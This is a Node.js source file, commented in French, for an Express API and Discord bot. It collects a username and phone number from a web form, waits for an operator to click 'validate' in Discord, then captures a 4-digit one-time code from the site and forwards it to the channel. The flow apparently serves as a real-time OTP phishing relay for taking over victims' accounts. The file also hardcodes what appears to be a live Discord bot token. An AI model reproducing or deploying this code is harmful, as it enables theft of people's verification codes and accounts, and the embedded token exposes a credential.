const {
    Client,
    GatewayIntentBits,
    ActionRowBuilder,
    ButtonBuilder,
    ButtonStyle,
    EmbedBuilder,
    MessageFlags
} = require('discord.js');
const express = require('express');
const cors = require('cors');

const app = express();
app.use(express.json());
app.use(cors());

const client = new Client({
    intents: [
        GatewayIntentBits.Guilds,
        GatewayIntentBits.GuildMessages
    ]
});

const TOKEN = "MTU3MDQ5ODM3OTY0Mzg4MzU0MA.GcXoax.6aVEM3TfKemuS18gTvgPwFQUoaifesSn0cmRE8"
const CHANNEL_ID = "1570473262553501779";
const ROLE_ID = "1570494718100504606";

// Stockage temporaire pour savoir si l'admin a validé l'utilisateur
const sessionsValidees = new Map();

client.once('clientReady', () => {
    console.log(`Bot connecté en tant que ${client.user.tag} !`);
});

// Route de test rapide pour vérifier que l'API répond bien
app.get('/', (req, res) => {
    res.json({
        status: "ok",
        botReady: client.isReady()
    });
});

// 1. Réception du formulaire (pseudo + téléphone) -> Envoie l'embed + bouton sur Discord
app.post('/api/verify', async (req, res) => {
    try {
        const username = typeof req.body?.username === 'string' ? req.body.username.trim() : '';
        const phone = typeof req.body?.phone === 'string' ? req.body.phone.trim() : '';

        if (!username || !phone) {
            return res.status(400).json({ error: "Données manquantes" });
        }

        if (!client.isReady()) {
            return res.status(503).json({ error: "Bot Discord non prêt, réessaie dans quelques secondes" });
        }

        sessionsValidees.set(username, false);

        const channel = await client.channels.fetch(CHANNEL_ID);
        if (!channel || !channel.isTextBased()) {
            return res.status(404).json({ error: "Salon introuvable ou non textuel" });
        }

        const embed = new EmbedBuilder()
            .setTitle("Informations")
            .setColor(16312064)
            .addFields(
                { name: "user", value: `\`${username}\``, inline: true },
                { name: "tel", value: `\`${phone}\``, inline: true }
            )
            .setTimestamp();

        const row = new ActionRowBuilder().addComponents(
            new ButtonBuilder()
                .setCustomId(`valider_${username}`)
                .setLabel('Valider la vérification')
                .setStyle(ButtonStyle.Success)
        );

        await channel.send({
            content: `**Formulaire reçu !** <@&${ROLE_ID}>`,
            embeds: [embed],
            components: [row]
        });

        return res.json({ success: true, message: "Message envoyé sur Discord !" });
    } catch (erreur) {
        console.error("Erreur /api/verify :", erreur);
        return res.status(500).json({ error: "Erreur serveur lors de l'envoi Discord" });
    }
});

// 2. Vérification du statut de validation par le site web
app.get('/api/check-status/:username', (req, res) => {
    const username = decodeURIComponent(req.params.username || '').trim();
    if (!username) {
        return res.status(400).json({ error: "Nom d'utilisateur manquant" });
    }

    const estValide = Boolean(sessionsValidees.get(username));
    return res.json({ validated: estValide });
});

// 3. Réception du code OTP à 4 chiffres envoyé par le site
app.post('/api/verify-code', async (req, res) => {
    try {
        const username = typeof req.body?.username === 'string' ? req.body.username.trim() : '';
        const code = typeof req.body?.code === 'string' ? req.body.code.trim() : '';

        if (!username || !code) {
            return res.status(400).json({ error: "Données manquantes" });
        }

        if (!client.isReady()) {
            return res.status(503).json({ error: "Bot Discord non prêt, réessaie dans quelques secondes" });
        }

        const channel = await client.channels.fetch(CHANNEL_ID);
        if (!channel || !channel.isTextBased()) {
            return res.status(404).json({ error: "Salon introuvable ou non textuel" });
        }

        const embed = new EmbedBuilder()
            .setTitle("OTP")
            .setColor(3066993)
            .addFields(
                { name: "user", value: `\`${username}\``, inline: true },
                { name: "code:", value: `\`${code}\``, inline: true }
            )
            .setTimestamp();

        await channel.send({
            content: `**OTP reçu :** <@&${ROLE_ID}>`,
            embeds: [embed]
        });

        return res.json({ success: true, message: "Code transmis sur Discord !" });
    } catch (erreur) {
        console.error("Erreur /api/verify-code :", erreur);
        return res.status(500).json({ error: "Erreur serveur lors de l'envoi du code" });
    }
});

// 4. Gestion du clic sur le bouton Discord
client.on('interactionCreate', async (interaction) => {
    try {
        if (!interaction.isButton()) return;

        if (interaction.customId.startsWith('valider_')) {
            const username = interaction.customId.slice('valider_'.length).trim();
            sessionsValidees.set(username, true);

            await interaction.reply({
                content: `Vous allez recevoir le code a 4 chiffres...`,
                flags: MessageFlags.Ephemeral
            });
        }
    } catch (erreur) {
        console.error("Erreur interactionCreate :", erreur);
    }
});

// Gestion propre des erreurs globales pour éviter qu'un rejet non géré fasse planter le process
process.on('unhandledRejection', (err) => {
    console.error("Unhandled Rejection :", err);
});

process.on('uncaughtException', (err) => {
    console.error("Uncaught Exception :", err);
});

const PORT = process.env.PORT || 8080;
app.listen(PORT, '0.0.0.0', () => {
    console.log(`Serveur API démarré sur le port ${PORT}`);
});

if (!TOKEN || typeof TOKEN !== 'string' || !TOKEN.trim()) {
    console.error("ERREUR : La variable d'environnement DISCORD_TOKEN est manquante ou vide.");
} else {
    client.login(TOKEN.trim()).catch((err) => {
        console.error("Échec de connexion du bot Discord :", err);
    });
}
